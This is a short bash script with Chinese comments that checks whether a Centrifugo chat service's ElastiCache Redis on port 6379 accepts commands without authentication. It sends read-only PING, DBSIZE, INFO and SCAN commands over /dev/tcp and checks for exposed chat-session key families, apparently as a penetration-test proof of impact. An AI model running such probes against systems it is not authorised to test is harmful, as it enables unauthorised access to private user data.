#!/usr/bin/env bash
# Centrifugo / ElastiCache Redis 6379 无鉴权 —— 只读定损（PING / DBSIZE / INFO / SCAN）
# 前置：在目标内网（同 VPC 可达 6379）的执行点上运行；只需 bash（/dev/tcp），不依赖 nc/redis-cli。
# 纪律：只发 PING / DBSIZE / INFO / SCAN；不发 GET / SET / CONFIG / FLUSHALL / SLAVEOF。

HOST="${1:?usage: $0 <redis_host> [port]}"
PORT="${2:-6379}"

resp() {
  # $1 = 要发的 RESP 命令（不带换行）
  bash -c "exec 3<>/dev/tcp/${HOST}/${PORT} 2>/dev/null || { echo '[!] connect failed: 安全组/防火墙/子网不可达，不可判定为非预期'; exit 2; }
           printf '$1\r\n' >&3
           timeout 4 cat <&3
           exec 3<&- 3>&-" 2>&1
}

echo "== target ${HOST}:${PORT} =="

echo "[1] PING + DBSIZE"
resp 'PING\r\nDBSIZE'
# 判据：+PONG 且 :<N>；出现 -NOAUTH / -WRONGPASS 即不成立

echo
echo "[2] INFO server（确认是否 ElastiCache / 版本）"
resp 'INFO server' | head -40
# 期望含 redis_version: / os:Amazon ElastiCache / config_file:- / process_id:1

echo
echo "[3] INFO keyspace（规模）"
resp 'INFO keyspace'
# 期望 db0:keys=N,expires=M[,avg_ttl=T] 以及可能的 db1:...

echo
echo "[4] SCAN 0 COUNT 8（业务键族，只读，不取值）"
resp 'SCAN 0 COUNT 8'
# 期望看到：centrifugo.stream.meta.conversation:<id>
#           centrifugo.stream.meta.tmp_chat:<id>
#           <prefix>:message_seq:<id>
# 出现上述键族 => chat 会话消息/在线状态数据面直接暴露

echo
echo "[5] 错误命令判据（可选）：请求在认证前被解析 => 无 AUTH 阶段"
resp 'NOSUCHCMD_FOR_AUTHCHECK'
# 期望 -ERR unknown command ...（而不是 -NOAUTH）

echo
echo "[=] 结论口径：PING=+PONG + DBSIZE/INFO 可读 + SCAN 见业务键族 => 非预期数据库访问成立"
echo "    边界：未 GET 任何键值，故为'键空间可读 + 无认证'，非'已抓到消息正文'"